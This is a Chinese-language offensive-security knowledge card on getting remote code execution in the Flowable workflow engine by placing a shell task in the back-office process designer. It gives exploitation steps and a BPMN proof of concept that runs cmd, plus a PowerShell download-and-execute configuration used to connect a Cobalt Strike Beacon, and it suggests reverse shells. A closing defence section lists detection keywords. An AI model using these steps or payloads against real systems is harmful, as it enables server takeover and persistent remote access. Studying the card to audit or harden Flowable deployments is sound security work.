---
id: web-java-rce-flowable-shell-task-powershell
title: Flowable BPMN Shell 任务滥用：后台流程设计器配置 command/arg，部署并启动流程执行 PowerShell 命令
type: scenario
domain: web
path: web/java/rce
technique: flowable-shell-task-designer-rce
aliases:
- Flowable ShellTask
- flowable:type=shell
- 工作流 Shell 任务 RCE
- serviceTask shell
- 流程设计器命令执行
- Flowable 流程引擎命令执行
tags:
- java
- flowable
- bpmn
- shell
- rce
- workflow
- admin
- powershell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V829
  verified_at: '2026-11-15T21:16:37+08:00'
  notes: 已对照原文与12张截图核对：学习平台跳转→login?userName→管理员（图1-3）、Flowable 设计器 Shell任务节点与 command/arg1..arg5/wait/outputVariable 配置（图4-6/11）、插入已有流程并在模型管理部署（图7/8）、培训需求申报发起（图9）、sec.txt 显示 haha（图10）、Cobalt Strike Beacon 上线 Administrator（图12）均与卡文一致。修正三处：BPMN 示例的 EchoTest 与实际 sec.txt 内容 haha 区分；触发条件不臆测 6.x 版本（原文未标注）；参数4按截图截断事实表述。--force 判定核实成立：既有 web-java-rce-flowable-script-execution-listener（script+language=js/JSR-223）、expression/delegateExpression 监听器、class 监听器三卡均为执行监听器实现类型，本卡为内置 serviceTask flowable:type=shell 的 command/arg 字段路径，BPMN 构造与 PoC 不同，dedup cos 0.867 属 related；跳过的越权跳转场景已由 web-generic-auth-redirect-username-session-issuance 完整覆盖。原文未声明 Flowable 版本，未设 affected_versions。未验证点：未复现环境。
---

## 一句话结论

Flowable 内置的 shell 任务在 BPMN 中通过 `<serviceTask flowable:type="shell">` 加 `command`、`arg1..argN`、`wait`、`outputVariable` 等字段配置操作系统命令；后台流程设计器若暴露 Shell 任务，拥有流程建模/部署/发起权限的用户即可把任意命令插入流程，部署模型并启动流程后以应用进程权限执行（文章用 PowerShell 成功写入文件并上线 Cobalt Strike）。

## 原理

- **Shell 任务是 Flowable 内置服务任务类型**：BPMN 里写 `<serviceTask id="shellEcho" flowable:type="shell">`，再通过 `<extensionElements>` 中的 `<flowable:field name="command" stringValue="cmd"/>`、`arg1..argN` 传入命令与参数，`wait` 控制是否等待、`outputVariable` 接收输出。
- **配置直接进入进程执行**：引擎解析这些 field 后拼成 command + args 交给操作系统执行，字段没有命令白名单/转义；因此 `command` 填 `cmd` 或 `powershell`，`arg1..argN` 填 `/c`、`-exec`、`bypass`、`-c` 与任意命令即可。
- **图形化设计器放大风险**：Flowable 的流程模板/模型设计器把 Shell 任务做成可视化节点（文章在左侧任务列表选中「Shell任务」并配置命令与参数）。后台用户不需要写 XML，填表即可生成恶意 BPMN。
- **需要部署+发起触发**：流程模板保存后要在「模型管理」里「部署」，部署后的流程定义才会被业务发起；随后在前台业务（文章的培训需求申报流程）发起该流程，开始节点后的 Shell 任务即执行命令。
- **验证方式**：文章给出的 BPMN 示例用 `cmd /c echo EchoTest > D:\content\sec.txt` 展示写法，实际测试写入 `sec.txt` 后访问显示 `haha`；再把命令改为 `powershell -exec bypass -c "(New-Object Net.Web...)"` 上线 Cobalt Strike Beacon，证明是完整的命令执行。
- **JSP 写入失败的原因**：文章尝试写入 jsp 文件后访问被直接下载，判断运行环境为内嵌容器/jar 包部署（无 Tomcat 目录解析），因此该路径不成立；命令执行本身已完成，无需依赖 JSP 落地。

## 触发条件

- 目标使用带内置 shell 任务类型的 Flowable 工作流引擎（原文未标注具体版本），且版本/配置未禁用 shell 任务类型（`flowable:type="shell"`）。
- 攻击者已获得可访问「流程模板/模型设计」并能「部署」和「发起」流程的后台权限（文章通过越权登录取得管理员身份）。
- 应用进程具备执行系统命令的权限；目标为 Windows 时可直接用 `cmd`/`powershell`，Linux 用 `/bin/sh`。
- 业务流程中存在可发起的入口（如培训需求申报），用于触发新部署的流程定义。

## 利用步骤

1. 登录后台，进入流程模板/模型管理，新建或编辑一个已有流程，在设计器的任务列表中选择「Shell任务」并拖入流程（开始事件之后）。
2. 配置 Shell 任务字段：`command=powershell`、`arg1=-exec`、`arg2=bypass`、`arg3=-c`、`arg4=<PowerShell 命令>`（或 `command=cmd`、`arg1=/c`、`arg2=echo ... > D:\content\sec.txt`）。
3. 保存模板，然后到「模型管理」执行「部署」，使新流程定义生效。
4. 在业务前台发起对应流程（文章的培训需求申报），提交表单触发流程启动。
5. 观察命令结果：检查写入的文件或外带通道；成功后可换成反弹 shell/Beacon 等完整载荷。
6. 清理：删除恶意流程定义/部署版本，避免残留。

## PoC

BPMN 片段（文章给出的等价写法）：

```xml
<serviceTask id="shellEcho" flowable:type="shell">
  <extensionElements>
    <flowable:field name="command" stringValue="cmd" />
    <flowable:field name="arg1" stringValue="/c" />
    <flowable:field name="arg2" stringValue="echo" />
    <flowable:field name="arg3" stringValue="EchoTest" />
    <flowable:field name="arg4" stringValue=">" />
    <flowable:field name="arg5" stringValue="D:\content\sec.txt" />
    <flowable:field name="wait" stringValue="true" />
    <flowable:field name="outputVariable" stringValue="resultVar" />
  </extensionElements>
</serviceTask>
```

设计器中实际配置（Windows 上线）：

```text
命令：powershell
参数1：-exec
参数2：bypass
参数3：-c
参数4："(New-Object Net.Web ...（截图为截断显示，实际为下载执行型 PowerShell 载荷，如 DownloadString+IEX）
参数5：空
等待：空
输出变量：空
```

流程启动后服务器执行命令；文章先以写 `D:\content\sec.txt` 验证（访问显示 `haha`），再用 PowerShell 成功上线 Beacon。

## 变体与关联

- 变体：Flowable 其它可配置任务/监听器同样可执行代码：`ScriptExecutionListener`（script+language=js，走 JSR-223）、表达式监听器（JUEL）、HTTP 任务等；审计时应把 `class/expression/delegateExpression/instance/script/shell` 各实现类型一起排查。
- 变体：Linux 目标把 `command` 改为 `/bin/sh`、参数 `-c`；无回显时用写文件/外带/DNS 验证。
- 关联：[[web-java-rce-flowable-script-execution-listener]]（同一流程设计器入口，但利用的是脚本执行监听器而非 shell 任务，字段与 PoC 不同）；[[web-java-expression-flowable-expression-listener-juel-rce]]、[[web-java-expression-flowable-class-listener-field-expression-rce]]（其它 Flowable 表达式/类监听器路径）。
- 边界：部分版本/配置可能禁用 shell 任务或限制可用任务类型；若设计器不暴露 shell 任务，可改用脚本/表达式监听器；运行环境无命令执行权限时失效。

## 检测与防御

- **禁用/限制 shell 任务**：在流程引擎部署校验中禁止 `flowable:type="shell"` 与含 `command/arg*` 字段的 BPMN；仅允许经过审核的任务类型白名单。
- **权限分离**：流程设计、部署、发起分别做 RBAC 与审计，不让业务管理员单独拥有部署任意 BPMN 的权限。
- **审计**：记录每次模型保存、部署与发起的操作人；定期扫描 ACT_RE_MODEL/ACT_RE_PROCDEF 中的 BPMN XML，检索 `type="shell"`、`command`、`arg1`、`powershell` 等关键字。
- **运行环境**：应用以低权限账号运行，限制可执行程序与网络外联；监控应用进程创建 `cmd/powershell/sh` 子进程及异常参数。
- **检测特征**：后台流程设计请求出现 `flowable:type="shell"`、`"command": "powershell"`、`-exec bypass`；部署后短时间内发起新流程；服务器出现由 Java 进程派生的命令行子进程。
